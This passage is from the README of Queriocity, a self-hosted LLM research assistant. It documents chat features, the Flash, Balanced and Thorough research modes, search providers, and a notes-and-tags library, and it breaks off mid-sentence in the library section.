<p align="center"><img src="doc/Queriocity_logo_o.png" width="50%"></p>

# Queriocity

> *Where **quer**y meets **curio**sity — and every answer carries its **cit**ations.*

Queriocity is a self-hosted, LLM-powered research assistant. It connects a local (or
OpenAI-compatible) language model to a private SearXNG search instance, stores your
conversation history and uploaded documents locally in SQLite, and serves everything
through a single Bun process.

![Queriocity screenshot](doc/queriocity_screen.png)

---

## Contents

- [User guide](#user-guide)
  - [What is Queriocity](#what-is-queriocity)
  - [Chats](#chats)
    - [Text-to-speech](#text-to-speech)
    - [Math](#math)
    - [Retrying an answer](#retrying-an-answer)
    - [Follow-up suggestions](#follow-up-suggestions)
    - [Exporting a chat](#exporting-a-chat)
    - [Connection recovery](#connection-recovery)
    - [Searching chats](#searching-chats)
    - [Searching within a chat](#searching-within-a-chat)
    - [Long chats: context and pinning](#long-chats-context-and-pinning)
  - [Research modes](#research-modes)
    - [Notes first](#notes-first)
    - [Search category filtering](#search-category-filtering)
    - [spejaren (small-web index)](#spejaren-small-web-index)
    - [Search providers](#search-providers)
  - [Resources](#resources)
    - [Chat attachment (ephemeral)](#chat-attachment-ephemeral)
    - [Library upload (persistent)](#library-upload-persistent-vector-searchable)
    - [URL and YouTube ingestion](#url-and-youtube-ingestion)
    - [Notes](#notes)
    - [Links and tags](#links-and-tags)
    - [Explore](#explore)
    - [Finding things in a large library](#finding-things-in-a-large-library)
    - [Resource detail and transforms](#resource-detail-and-transforms)
    - [Changing the embedding model](#changing-the-embedding-model)
  - [URL fetching](#url-fetching)
  - [Preventing data exfiltration](#preventing-data-exfiltration)
    - [Three levels of protection](#three-levels-of-protection)
    - [Outbound channels](#outbound-channels)
    - [Locked spaces](#locked-spaces)
    - [Confidential collections and resources](#confidential-collections-and-resources)
  - [Prompt templates](#prompt-templates)
    - [Prompt Studio](#prompt-studio)
  - [Settings](#settings)
    - [Languages](#languages)
  - [In-app guide](#in-app-guide)
  - [Image generation](#image-generation)
  - [Spaces](#spaces)
    - [Collections](#collections)
    - [How memory works](#how-memory-works)
    - [Memory about you](#memory-about-you)
  - [Monitors](#monitors)
- [Installation guide](#installation-guide)
  - [Requirements](#requirements)
  - [Installation](#installation)
  - [Environment variables](#environment-variables)
  - [Running](#running)
  - [Docker](#docker)
  - [Example deployment](#example-deployment)
- [Admin guide](#admin-guide)
  - [User management](#user-management)
  - [System settings](#system-settings)
  - [Importing from Claude AI](#importing-from-claude-ai)
  - [Backup](#backup)
- [Architecture overview](#architecture-overview)
- [Dependencies and licenses](#dependencies-and-licenses)
- [AI transparency (EU AI Act Article 50)](#ai-transparency-eu-ai-act-article-50)
- [License](#license)

---

# User guide

## What is Queriocity

Queriocity is a private research assistant you run on your own hardware. The one exception is opt-in: an admin can offer [cloud models](#choosing-a-model-per-message) for single messages, and a message sent to one is not private. It is designed for:

- **Research questions** — ask anything and get a cited answer backed by live web search
- **Document Q&A** — attach PDFs, images, or text files and interrogate them in conversation
- **Persistent knowledge base** — upload documents to your library so the assistant can draw on them across many conversations
- **Linked notes** — save answers as notes, link them Zettelkasten-style with tags and `[[wikilinks]]` (the assistant can suggest the links), browse them as a tag tree, topic map and graph, ask questions of them first, and export everything as an Obsidian vault
- **Contextual workspaces** — group related chats into spaces with shared memory and file references
- **An assistant that remembers** — spaces accumulate facts from your conversations and recall the ones relevant to each question; optionally, a short personal profile applies across every chat

## Chats

Start a chat from the sidebar. Type a question and choose a [research mode](#research-modes) before sending. Follow-up questions resolve pronouns and references automatically ("When was it founded?" after asking about a company works as expected). Chats can be assigned to a [space](#spaces) at any time from the chat header.

The first message in a chat can be collapsed to save space — useful when the prompt is long or contains an attachment. Click the **▾** icon in the top-right corner of the message to collapse it; click the truncated preview to expand it again. When opening a monitor run session the first message (the recurring query) is collapsed by default.

The **chat input bar** at the bottom can also be collapsed to give the full viewport height to the conversation. Click the chevron (▾ / ▴) at the top of the input area to toggle between collapsed and expanded.

### Text-to-speech

Every assistant message has a small **speaker icon** (🔊) in its bottom-right corner. Click it to have the response read aloud using the browser's built-in Web Speech API. The icon turns blue and switches to a stop icon (🔇) while speaking; click again to stop. Starting a new message automatically cancels the previous one. Markdown syntax, code blocks, and citation markers are stripped before reading.

The **Chats** view lists all your conversations with infinite scroll. Use the **Active / Created** toggle in the top-right to sort by most recently active or by creation date.

### Math

Answers and notes render LaTeX math with KaTeX: `$…$` or `\(…\)` inline, `$$…$$` or `\[…\]` as a
display block (models emit both styles; the backslash forms are converted before rendering). A `$`
followed by a digit is treated as money unless the same line closes it as math — `costs $5 and $10`
stays text, while `$0.98$` or `$30^\circ$` render as math. Code spans and blocks are never touched.
Rendering happens on display, so an older answer benefits from a fix without being regenerated.

### Retrying an answer

Under a finished answer, **Retry** re-runs the same question and replaces the previous answer
rather than appending a second one. To retry *differently*, change the research mode (or the
search categories) first and then hit Retry — the retry uses whatever is selected at that
moment. Retries always bypass the short-lived answer cache, so you get a genuinely new run.

### Answer cache

Identical questions are cached for 5 minutes and replayed instantly. The cache key covers the
question, the research mode, your user and space, any pinned files or memories, your custom
prompt, **and the preceding conversation** — so the same follow-up wording ("Is it officially
shut down?") in two different chats does not collide. A replayed answer is a full turn: it is
saved to the conversation and carries its sources, so citations remain clickable. Failed
generations are never cached.

### Follow-up suggestions

After a substantial answer, up to three suggested follow-up questions appear as chips just above
the message box. Click one to ask it. They sit inside the input area, so the collapse chevron
hides them along with the mode buttons and the text field — worth knowing on a phone, where three
wrapped chips otherwise take a visible bite out of the conversation.

They are generated by the flash model from the question and answer, and are skipped entirely for
short answers, images, and cancelled runs — if the model is slow or unavailable, no chips appear
and nothing else is affected. Turn them off per user in **Settings** (see [Settings](#settings));
disabling skips the call rather than hiding its result.

### Exporting a chat

The **Export ▾** menu under a finished chat offers:

- **Download full chat (.md)** — every message, with sources.
- **Download last answer (.md)** — the final assistant message only, handy after asking for a
  summary.
- **Print / Save as PDF…** — opens the browser's print dialog; choose "Save as PDF" as the
  destination to get a file. The printed page drops the sidebar, input box and on-screen
  controls, and prints black-on-white regardless of the dark theme. Text stays selectable and
  links stay clickable. The filename comes from the browser, not from the chat title.

Only what is currently expanded gets printed — expand a collapsed sources list or thinking
block first if you want it included.

### Connection recovery

Long answers survive a dropped connection. The server keeps generating for
`STREAM_RESUME_GRACE_MS` (default 90 s) after the browser disappears, buffering everything it
produces; when the browser comes back it asks for what it missed and the answer continues
where it left off, rather than restarting or being lost. Pressing **Stop** cancels the run
explicitly, so stopping still stops.

### Searching chats

The search box at the top of the Chats view searches both **chat titles and message content** across your full history. Results appear after a short debounce and are capped at 100 matches. The sidebar also has a quick title-only filter for the currently loaded chats.

### Searching within a chat

Press **Ctrl+F** (or click the 🔍 icon in the chat header) to open an in-chat search bar. Matching messages are highlighted with a yellow ring and the active match scrolls into view. Use **▲ ▼**, **Enter** / **Shift+Enter** to navigate between matches; **Escape** closes the bar. Text matches are also highlighted inline in user messages.

### Long chats: context and pinning

The model reads only so much at once (its context size: `CONTEXT_TOKEN_LIMIT` for env models, **Context tokens** for those in Admin → Models). When a chat grows past that, the
oldest messages are dropped from what it sees — or, with the *Compress dropped history* admin
setting on, summarised in Balanced and Thorough. The chat itself is never changed; only the
model's view of it.

- **Context meter** — beside the export menu under the latest answer, e.g. *Context 64%*. The bar
  shows how the last turn's input was spent: instructions and memory, pinned messages, summary,
  recent messages, and search results and fetched pages (in Balanced and Thorough, everything the
  run read); the rest is free. It turns amber at 80% or once anything has
  been dropped. Tap it for the breakdown, in characters. The budget is 80% of that context size
  converted with `CHARS_PER_TOKEN` (default 4, fine for English; Swedish and other languages may
  need a lower value), so the percentage is only as accurate as that ratio. The latest
  report is stored with the chat, so meter and dividers reappear when you switch back to it.
- **Dividers** — a dashed line in the chat marks where the model's view begins: *no longer seen*
  above it, or *seen only as a summary*, with **Show summary** revealing the exact text the model
  got. The summary is stored with the chat and extended turn by turn, so normally nothing is
  lost; *no longer seen* appears only if a summary had to be rebuilt over a range too large for the
  summariser (after deleting a turn or pinning or unpinning an old message, which forces a rebuild).
- **Pinning** — the pin icon under any message keeps it in full however long the chat gets; only
  unpinned messages are dropped or summarised. A message with an **attachment is pinned
  automatically**, since the conversation is usually about the document; unpin it if not. Pins are
  stored with the chat. If the pinned messages alone no longer fit, the oldest is shortened (its
  beginning kept) and the meter says so — for a document that large, add it to the library
  instead, where it is searched rather than read whole.
- **Deleting a turn** — the bin icon in a question removes it and its answer from the chat, e.g.
  a document attached to the wrong chat. Its chat-search entries and generated images go too;
  memories already extracted from it stay (delete them under Memories). The meter reappears on
  the next turn. Stopping a run before any answer arrives stores nothing.

## Research modes

Queriocity runs every chat request in one of three research modes (Flash, Balanced, Thorough), selectable per message in the chat input bar. A fourth **Image** mode is available when `IMAGE_BASE_URL` is configured — see [Image generation](#image-generation).

### Flash

Bypasses all search infrastructure entirely. The model answers directly from its training
knowledge with no web search, no query reformulation, and no tool calls. Responses are
capped at ~5 sentences. Use this for quick factual questions where latency matters
and web freshness is not needed. Attachments are disabled in this mode. Query length is
capped at 200 characters.

The model used in flash mode can be overridden via `FLASH_MODEL=small` to use the 
small/reformulation model instead of the main chat model. Leaving it unset is a perfectly good
setup: flash is fast because it skips search, reformulation, tool calls and multi-step rounds —
that is where the time goes — not because of which model answers.

### Balanced *(default)*

A small model first rewrites the user's question into optimized search queries, which are
executed before the main model starts. For example, "what's the latest on the mars mission?"
might become `NASA Mars mission 2026 latest news`. The main model then
receives pre-fetched results and may issue further searches (up to 2 queries at a
time) before answering. Answers include inline citations `[1][2]` and are always in the same
language as the user's question. Hovering a `[N]` marker shows the source's title, domain and
a short snippet; clicking it highlights that source in the list below the answer.

The rewrite is instructed to keep any wording that pins down *which* thing you mean — an
apposition ("DOGE, the department run by Elon Musk"), a field, a company, a time period — even
though it otherwise strips the question down to keywords. Dropping such a qualifier sends the
search to a different subject entirely. As a backstop, your original question is searched
alongside the rewrites whenever it is short enough (≤12 words) to make a usable query and no
rewrite already covers it, and a rewrite that mangles a name you wrote (splitting "DOGE" into
"do ge") is discarded.

Within a turn, a follow-up search that merely rephrases one already run is skipped and the model
is told to try a different angle instead — with only two tool rounds, a repeated query costs a
quarter of the mode's entire search budget.

The final step is reserved for writing: on it the search and fetch tools are withheld
entirely, so the model can only produce prose. Without this a model facing weak search results
can spend every step searching and write nothing at all, leaving the answer to a single-shot
fallback pass. Thorough mode is exempt, since its writer phase always runs.

Query reformulation can be disabled in **Admin > System settings > Search** for setups where small-model latency is a concern — the raw user query is then sent directly to search.

- 2 LLM-reformulated pre-fetched queries, plus your raw question when it qualifies as a backstop (or the raw query alone when reformulation is disabled)
- Up to 3 LLM steps, of which the first 2 may call tools (the last writes the answer); up to 2 parallel search queries per step
- 8 results per web-search query
- If `RERANK_MODEL` is configured, pre-fetched results are reranked by relevance and pruned to **Top N** before the model sees them

### Thorough

A two-phase pipeline. Phase 1 is a dedicated **researcher** run: the model explores the
topic from multiple angles, calling `web_search` (up to 3 queries per call) up to 5 times
in total, finishing by calling a `done` tool — which ends the research phase immediately,
so a run that gathers what it needs early doesn't pay for the remaining steps. Phase 2 is a
separate **writer** pass that receives all deduplicated sources and synthesises a final,
well-structured answer. Slower, but significantly more comprehensive. Responses are always in
the same language as the user's question.

Your custom prompt (**Settings → Personalization**) and any injected memories apply to the
writer pass as well as the researcher, so an instruction like "always answer in Swedish" or
"be concise" governs the answer you actually see.

- Up to 3 pre-fetched queries (10 results each), plus your raw question as a backstop on the same terms as balanced
- Up to 5 LLM steps in the researcher; up to 3 search queries per step, with repeats of an earlier query skipped
- Separate writer model pass for the final answer
- If `RERANK_MODEL` is configured, accumulated sources are reranked by relevance and pruned to **Top N** before the writer pass, improving synthesis quality
- The sources handed to the writer are fitted to the context budget (`CONTEXT_TOKEN_LIMIT`): each is trimmed to an equal share, and the lowest-ranked are dropped rather than clipping every source below the length that can support a citation

### Notes first

**Notes first**, in the sources picker under the input (shown once you have notes; remembered),
asks for an answer from your own notes before the web — "ask your Zettelkasten". The notes most
relevant to the question are retrieved, plus the opening of each note they link to or are linked
from, and cited as `[N1]`, `[N2]`… In Balanced and Thorough the initial web search is skipped when
the notes hold anything relevant; the researcher can still search for what they don't cover and is
told to say which parts come from the notes. The general library excerpts then leave notes out, so
the same note is not sent twice. Flash answers from the notes alone. Budget: Admin →
Settings → *Notes-first budget*.

### Search category filtering

In **Balanced** and **Thorough** modes, an **All ▾** button appears at the right end of the mode row. Click it to restrict search to one or more topic categories:

| Category | SearXNG equivalent |
|---|---|
| **news** | news engines |
| **science** | science engines |
| **discussions** | social media / forum engines |
| **tech** | IT / technology engines |

Categories are multi-select — e.g. "news+science" searches both simultaneously. When no category is selected (the default), all engines are used. The button label shows the active selection (e.g. `news+discussions ▾`).

With [spejaren](#spejaren-small-web-index) configured, **discussions** and **tech** restrict it too (to its `forums` and `docs` filters), while **news** and **science** leave it out, since it has no index for them.

### spejaren (small-web index)

spejaren is a self-hosted search engine over small, hand-picked websites. When `SPEJAREN_URL` is set, every web search also queries it, in parallel with SearXNG:

- Its hits are added on top of SearXNG's (`SPEJAREN_COUNT`, default 4), interleaved with them, and ranked on equal terms by the reranker. Each snippet starts with a `[spejaren · site · language · date]` header and is a passage chosen for the query.
- Several hits from one site are kept; the one-result-per-domain rule applies to SearXNG's results only.
- It never delays or breaks a search: a request that fails or takes longer than `SPEJAREN_TIMEOUT_MS` (default 3000 ms) contributes nothing.
- It does not count toward the keyed-API fallback, whose rules judge SearXNG's results alone.
- `fetch_url` asks spejaren for its indexed copy of a page first, and fetches the page live only when spejaren does not have it. The copy is labelled with its crawl date.

### Search providers

SearXNG, spejaren and the keyed API (Mojeek) are search *providers*, each with a role:

- **Primary** — always queried; its results are the base list (SearXNG by default).
- **Supplement** — queried in parallel, with reserved slots of its own on top of the primaries' (spejaren by default, `SPEJAREN_COUNT` slots).
- **Fallback** — queried only when the primaries come back thin (fewer than `SEARCH_API_MIN_RESULTS`, or no major engine contributed), within `SEARCH_API_MAX_PER_REQUEST` calls per request (Mojeek by default).

The env vars above set the defaults. Admins can override them under **Admin → Search** without a restart: enable or disable providers, change roles, weights and reserved slots, set per-engine weights for SearXNG (an engine at weight ≥ 1 is *major*, replacing `SEARCH_MAJOR_ENGINES`), choose which providers are trusted for [locked spaces](#locked-spaces), and switch the merge method:

- **Legacy** (default) — primaries in order, deduplicated by domain; a fallback's results appended (or put first when only niche engines answered); supplements interleaved.
- **Rank fusion** — weighted Reciprocal Rank Fusion: each page scores `weight × engine weight / (k + rank)` summed over every provider that returned it, so pages several providers agree on rise. Reserved slots still apply.

Two limits, both off (0) by default:

- **Monthly quota** per provider — calls allowed per UTC calendar month, counting every attempted call (APIs bill per request). Once used up the provider is skipped until the next month and the others carry on; the panel shows "used this month" against it. Use it on any paid provider, especially one without a spending cap.
- **Web searches per question**, set separately for balanced, thorough, image and monitor runs — search queries one question may make in total, pre-search and researcher steps included. Unlimited, balanced uses about 5 (at most ~9) and thorough about 10 (at most ~19). With a limit set the model is told its remaining budget in the system prompt and in every search result, queries beyond it are not run (and the model is told so), and the pre-search skips its raw-question safety net when that would leave fewer than two queries for follow-up. Fewer queries also means fewer blocks from SearXNG's upstream engines. It does not apply to the trusted search of a locked space. A policy saved with the earlier single limit keeps that value for every kind.

SearXNG *infoboxes* are used as results, ahead of the list. This matters for Wikipedia, whose SearXNG engine by default (`display_type: ["infobox"]`) emits nothing else — the infobox carries the article's lead extract.

A provider that keeps failing is flagged in red with the reason it gave — for a keyed API this is where an exhausted prepaid balance or a revoked key shows up (Mojeek reports these in its response `status`). The panel also shows per-provider counters since server start — calls, failures, latency, hits, and how many survived merging — to tune weights against. API keys always stay in env. **Reset to env defaults** discards the saved settings.

---

## Resources

There are three ways to bring file content into a conversation, plus [notes](#notes) — the resource
you write yourself rather than upload.

### Chat attachment (ephemeral)

Click the **paperclip** icon next to the message box and pick a file. The file is sent to
the server, its text is extracted (PDF text layer, OCR for images, plain text for
everything else), and up to the configured character limit (default 20 000, ~5 000 tokens) of that text are injected into the message
you are about to send. The file itself is **not stored** and never enters the library — but the
message is saved with the chat like any other, so the extracted text is part of that conversation.
In a space it is also indexed for chat-history search, once, on the turn you attach it.

The character limit is configurable in **Admin > System settings > Attachments**. When a document
is longer, the attachment chip says so (*only 20k of 85k characters*) and offers **Add to library
instead**: the whole file is uploaded to your library (and tagged to the chat's space, if any), where
questions find the relevant parts rather than reading only the beginning. Not offered in a locked
space, since a library resource is reachable from every chat. Outside a space the library is
searched when *Chat RAG* is on (Settings).

Use this when you want to ask a one-off question about a document: *"Summarise this
contract"*, *"What are the key findings in this paper?"*

Supported: PDF, plain text, Markdown, CSV, HTML, and images (via vision LLM with Tesseract OCR fallback)

> When a file is attached to the message, reformulation and pre-search are skipped entirely
> in all research modes. The model reads the file content directly and decides autonomously whether
> any web search is needed.

### Library upload (persistent, vector-searchable)

Open the **Resources** view in the sidebar. Upload a file there and it is ingested into the
library: the text is chunked, each chunk is embedded with the configured embedding model,
and the chunks + embeddings are stored in SQLite (via the `sqlite-vec` extension).

In balanced and thorough modes, if you have files in your library, relevant excerpts are automatically retrieved and injected as context (see also 'spaces' where the behaviour is a bit different). The model also has access to an `uploads_search` tool in every conversation and can semantically search your library at any time — even without you mentioning the file
explicitly.

The library is useful for building a personal knowledge base of PDFs, notes, or research papers that the assistant can draw on across many conversations.

Note the difference from a **chat attachment**: a library file is only ever surfaced as retrieved
excerpts, so it suits knowledge you want available across conversations. When you want to discuss a
document *as a whole*, attach it to the message instead — the full text then goes into the model's
context. An attachment is embedded once, on the turn you attach it, so this costs nothing extra on
subsequent turns.

Deleting a file removes its chunks and embeddings with it.

Max upload size: 50 MB.

### URL and YouTube ingestion

Click **+ Add URL** in the Resources view to permanently ingest a web page or YouTube video into your library. The content is fetched server-side, chunked, embedded, and stored exactly like an uploaded file.

- **Web pages** — the page is fetched and its text extracted (same pipeline as the `fetch_url` tool).
- **YouTube videos** — paste any YouTube URL (`youtube.com/watch?v=…`, `youtu.be/…`, shorts, embeds) and the video's transcript is fetched automatically via the YouTube transcript API. No local download or `yt-dlp` required. The transcript is stored as a searchable document.

Ingested URLs work the same as uploaded files: they appear in the Resources list, can be tagged to spaces, and are available to the `uploads_search` tool.

### Notes

A **note** is a resource you write rather than upload. Click **+ New note** in the Resources view,
give it a title and some markdown, and it is chunked and embedded exactly like an uploaded file — so
it can be tagged to spaces, is searched by `uploads_search`, and appears in the same list. Unlike a
file, a note stays editable.

This fills the gap between the two things Queriocity already stores. A [space memory](#how-memory-works)
is a sentence, selected by relevance against a token budget and liable to be rewritten by compaction.
A library file is fixed once uploaded. A note is text you own, kept exactly as written, for as long
as you want it.

Three ways to make one:

- **Write it.** *+ New note* in the Resources view, with a preview toggle.
- **Save an answer.** Every assistant message has a notebook icon next to its speaker icon. Clicking
  it opens the editor pre-filled with the answer and the question that produced it as a title, so a
  result worth keeping does not have to be exported or pasted into a memory. The cited sources are
  appended as a list keeping their original numbers (`- **[3]** [Title](url)`), and the answer's
  `[n]` markers stay plain in the text. The note view pairs the two as the chat does — superscript
  markers, a click highlights every use of a source and its line in the list — so each URL is
  written once and the note stays easy to edit. Notes saved before this were converted at startup,
  wherever the list already held the URL.
- **Transform a resource.** See below.
- **Split a long one.** The scissors beside a long answer (or **Split into notes** on a long note)
  has the chat model propose it as several short notes, one idea each, keeping the citation markers.
  Each is titled by the concept or claim it holds, not the section it came from, and never says "the
  study"; the wording is kept and nothing is added (unlike Explore's *Save notes*, which explains
  concepts in general terms too);
  each part gets only the sources it cites. Each part comes with 1–3 proposed tags, preferring tags you already
use, editable in place. Untick parts you don't want, edit titles and text (✎, with
a preview), **merge** a part with the next one, or describe how you want it split ("fewer notes",
"one per section") and **Try again**. Nothing is saved until **Save**. From
  an answer an optional overview note links the parts — its title and a short summary are proposed
  from the answer itself (not the chat's question) and can be edited; from a note the parts are *made from* it, keep
  its tags, and can be linked from it under See also. At most 24 000 characters per split.

A note reaches a conversation three ways: as retrieved excerpts, like any other resource; in full
by picking it from the notebook icon beside the paperclip in the chat input; and with
[Notes first](#notes-first), which answers from your notes and the notes they link with before the web. Only notes can be
attached that way — a file's text is stored solely as overlapping excerpts, so injecting it would
repeat passages; the paperclip already covers sending a document whole.

**Authorship and review.** Every note records who wrote it: you, or the model that wrote it (an
answer saved as a note, a transform, the parts of a split, and notes Explore saves). The note's
*Authorship* section says which, and a model's note stays marked *unreviewed* until you click **Mark
reviewed** (or tick the box when saving an answer). Editing a note does not count as a review: a fixed
typo is not a checked claim. Changing the text of a model's note marks it *edited by you* — the model
stays its author — and the editor then offers *I have reviewed the whole note*, to mark it reviewed in
the same save. Notes saved before this was recorded show *author unknown*; **I wrote
this** or **A model wrote this** settles it, once — a recorded author is never changed. A note also has a status — *current*,
*draft* or *outdated* — and reviewing a draft makes it current. The Resources list marks unreviewed,
unknown, draft and outdated notes. [Notes first](#notes-first) leaves outdated notes out and tells the
model which of the notes it was given you have not vouched for, naming those you edited apart from
untouched drafts. Only notes have this: a file's text is
extracted, not written, so there is nothing to review in it.

**Earlier versions.** When the model reworks one of its own drafts (Explore's *Save notes*, below), or
you change the text of a note a model wrote, the version replaced is kept under *Earlier versions* in the note, with **Restore**. Restoring keeps the
current text as a version in turn. The newest ten are kept.

### Links and tags

Notes can link to each other, Zettelkasten-style, and any resource can carry tags.

- **Links.** Write `[[Title]]` (or `[[Title|label]]`) in a note to link to another note or resource
  by its title — or tap **Insert link** in the editor and pick one from a list, which works better on
  a phone; typing `[[` opens the same list. Matching ignores case. A link to a title nothing has
  yet is kept and shown as **Create note "…"**, so writing the link first and the note later works.
  Renaming a resource rewrites `[[Old title]]` in every note linking to it. Deleting one leaves the
  links to it dangling, so they reconnect if a resource with that title comes back; tick the option in
  the delete dialog to turn them into plain text instead. Code spans and blocks are
  never parsed as links.
- **Backlinks.** A resource's detail view lists what it **links to** and what is **linked from** it.
- **Chat of origin.** A note saved from an answer remembers its chat and shows **Saved from chat**,
  which opens that conversation scrolled to the answer, briefly outlined. The answer in turn shows
  **Saved as note:** with a link to each note made from it. If the chat is deleted the note stays and
  the link disappears. Notes saved before this was recorded are linked to their chat once, at
  startup, when their opening text matches exactly one of your answers.
- **Tags.** Hierarchical, lowercase, `/`-separated (`#ml/rag`), on any resource, set in the detail
  view or the note editor. The small model's topics are offered as **suggested** tags, one tap to
  adopt — they are no longer applied automatically, and your tags are never overwritten when a note
  is re-summarised. Suggestions prefer the tags you have: a topic naming one of your tags, or its last
  segment, is offered as that tag (`roses` → `#plants/roses`), as is one close to it in meaning
  (embedding cosine ≥ *Tag match similarity*, default 0.8 — each topic's nearest tag and score is logged as `[tags] topic …` to calibrate it), and
  tags that similar resources share join them under **Your tags**; the remaining topics are listed as
  **New** — placed beside the nearest tag when one is related (cosine ≥ *Tag placement similarity*, default 0.6: `tulips` near
  `#plants/roses` is offered as `#plants/tulips`, under a tag that already has sub-tags, else beside
  it), otherwise at the top level. Without embeddings, matching falls back to names. A tag disappears once nothing carries it.
- **Inline tags.** `#tag` or `#tag/sub` written in a note's text is added to its tags on save and
  shown as a tappable tag (opening the library filtered on it). Removing it from the text leaves the
  tag on the note — the tag field is what counts; remove it there. Headings (`# Title`), `#12`,
  `page#anchor` and code are not tags.
- **Connections.** A small diagram in the detail view of the resource's explicit neighbourhood, one
  or two steps out: links both ways (solid), notes made from it (dashed) and the chat a note was saved
  from (dotted) — a chat ties together every note saved from it. Tap a node to open it. Laid out once,
  not animated, so it stays light on a phone; full width at a fixed height; capped at 40 nodes.
- **Suggested links.** **Suggest links** under a note's Links asks the small model which of its
  similar resources (the ones *Similar content* would show) the note should link to, and from which
  phrase in the note. **✓** writes the link — the phrase becomes `[[Title|phrase]]`, or the link goes
  under **See also** when no phrase fits; **✕** dismisses it for good. **Explore → Link notes** does
  the same for many notes in a row (notes without links, or all), skipping notes with nothing to
  suggest — the way to organise a backlog of notes saved from chats. Without a working small model
  the similar resources are offered as See-also suggestions.
- **Similar content.** Up to six resources closest in content, found from the vectors already stored
  for retrieval. With a reranker configured (`RERANK_MODEL`), it then judges the twelve nearest by
  title and summary, and only those reaching a minimum relevance are shown (Admin → Settings,
  default 0.5). Without one, or if the call fails, a minimum cosine similarity applies instead
  (default 0.5; what counts as similar depends on the embedding model, so the server logs
  `[related] similarities` for each view to calibrate it). Nothing shown beats showing something
  unrelated. To calibrate either threshold on a real library, **Admin → Similarity**
  scores your own most recent 40 resources pairwise exactly as this box does and marks the pairs
  that would be shown. They are suggestions: **Link** adds `- [[Title]]` under a
  **See also** heading in the note (from a file, **Link from it** adds the link in the similar note
  instead), and tags that two or more similar resources share are offered in the tag editor. Already
  connected ones say **Linked**.

Tags organise and filter; they deliberately have **no effect on retrieval**, so you can tag freely
without changing what the model sees. That keeps the three groupings distinct: a **space** is where
you work (chats, memory, lock), a **collection** is a shelf you attach to a chat as context, and a
**tag** says what something is about.

### Explore

**Explore** in the sidebar is the overview of how the library is organised, in four tabs:

- **Tags** — every tag as a collapsible tree with counts (`3 · 12 incl. sub-tags`: carried directly,
  and by anything under it). Tap a tag to open the library filtered on it; the **⋯** menu renames
  (sub-tags move along, an existing name merges), **moves it under** another tag (`#roses` under
  `#plants` becomes `#plants/roses` — a rename, so the same applies), deletes, or shows it in the
  graph. **Tidy tags…** asks the small model to look over the whole tree and propose renames —
  merging synonyms, plurals and translations, nesting a tag under the one it belongs to, grouping
  siblings under a new parent — with tags close in meaning found by embedding first and handed over
  as hints. Each proposal is ticked to apply as an ordinary rename; one touching a tag an earlier
  proposal changes is dropped, so running it again after applying may find more. **To organise**
  at the bottom opens resources **without tags** and notes **without links**.
- **Topics** — your notes grouped by what they are about, from the vectors already stored for
  retrieval: no tags or links needed, so it also covers what you haven't organised yet. Notes are
  merged into a topic while their average similarity stays above a threshold (Admin → Settings,
  *Topic map similarity*, default 0.6; **Coarser** / **Finer** step it per view); groups under three
  notes are listed as *not in any topic* rather than forced into one. The small model names each
  topic and suggests a tag, preferring yours; names are cached until the topic's notes change. Each
  topic shows what it lacks — the tag most of it shares (*9 of 14 tagged #ml/rag*), a warning when it
  spreads over unrelated tags, notes without links, and near-duplicates — with actions: **Tag all**
  (adds the tag, keeps the others), **Create overview note** (links all its notes), **Link these
  notes** (the Link notes queue for just this topic) and **Show in graph**. *All resources* includes
  files and pages. Up to the 2 500 most recent are grouped.

  **Map** (the default; **List** shows the cards) draws the same topics in two levels. First as
  **bubbles** — one per topic, sized by its notes, joined to related topics (thicker = more alike).
  Tap a bubble, or **Show all notes**, for the **note map**: every note as a dot coloured by its topic
  — including notes with no links, which the Graph tab cannot show — joined by faint dotted lines to
  its three most similar notes, so topics settle into islands, with real `[[links]]` drawn solid on
  top. On the all-notes map each island carries its topic's name. At most the 1 000 most recent notes
  are drawn. **Show its card** jumps to the topic's card and actions in the list.
- **Graph** — the whole library's explicit connections (the same edges as Connections), filtered by
  tag subtree, space or collection, optionally with the chats notes were saved from. Nodes are
  coloured by top-level tag; resources with no connection are left out (the tag tree finds them).
  The drawing fills the screen and is laid out for its actual size, so a large monitor spreads the
  nodes out rather than magnifying them. **Colour by topic** instead of tag, or highlight one topic;
  a topic's notes without links are not in the graph, and it says how many. Drag to pan, zoom with the buttons or the wheel, tap a node
  to open it. Capped at the 300 best-connected nodes, with a note when more were left out; labels
  show from the start when there is room for them, otherwise once zoomed in.
- **Link notes** — goes through notes one at a time with their [suggested links](#links-and-tags):
  notes without links, or all notes. Accept or dismiss each; a note with nothing to suggest is
  skipped. The queue is fixed when started, so accepting links does not reshuffle it. Each note costs
  one small-model call (and a reranker call, if configured), so a first round over a large backlog
  takes a while.

**Graph or note map?** Both draw notes as dots; the lines mean different things.

| | **Graph** tab | **Topics → Show all notes** |
|---|---|---|
| Lines | Connections you made: `[[links]]`, *made from*, optionally the chat a note came from | Each note's three most similar notes (dotted), with real links on top |
| Which notes | Only those with at least one connection | Every note, linked or not |
| Position | Decided by your links | Decided by content: notes about the same thing cluster |
| Colours | By tag (or topic) | By topic |
| Filters | Tag, space or collection; chats on or off | Notes or all resources |

The graph shows the structure you have built; the note map shows the structure already in your
content. Read together, an island on the note map with few solid lines is a set of notes that belong
together but are not linked yet — where **Link these notes** or **Create overview note** pays off.

### Finding things in a large library

Once the library passes a handful of resources, a filter bar appears above the list:

- A **filter box** over filename, summary, tags and suggested topics — what you are likely to
  remember about a document. Chunk *content* is deliberately not searched here; that is what the model's
  semantic search is for, and a substring match against every excerpt would return hits the list
  cannot explain.
- **Grouping chips** with counts (the *Workspaces* row) — every space and [collection](#collections)
  holding a resource, plus **In no space** — so you can see and browse the grouping you already have
  rather than only apply it. A resource in several appears under each.
- **Type chips** — *Files* (uploads), *Web pages* (ingested URLs) and *Notes*, each counted; shown
  once the library holds more than one kind. Clicking the active one clears it.
- A **tag row** that drills down one level at a time: the top-level tags first, then — once one is
  picked — its sub-tags. Picking `#ml` shows everything tagged `#ml` or anything under it. The
  picked tag can be **renamed** (its sub-tags move with it, merging into an existing tag of the new
  name) or **deleted** from every resource.
- **Colours follow the axis**, in the bar and on each row alike: workspaces indigo, tags green, types
  sky blue. Each row's icon gives its type: a document for a file, a globe for a web page, a notebook
  for a note.
- **Tag chips on each row are clickable**, and narrow the list to that tag — an axis that cuts
  *across* projects, unlike spaces which follow them.

There is no folder concept. A resource is put in a space or collection from that space's own panel,
or from the resource's detail panel — the first suits setting a grouping up, the second suits filing
a document you are already looking at. The panel's **+ Tag resource** picker has the same filter box
and type chips, and stays open after each pick, so several resources can be tagged in a row. Both the
picker and the panel's list of tagged resources are ordered by type, then title, with the type icons.

For reference material that belongs to no conversation, a [collection](#collections) groups resources
without the chats, memory and lock a space carries. Collections appear among the chips above like any
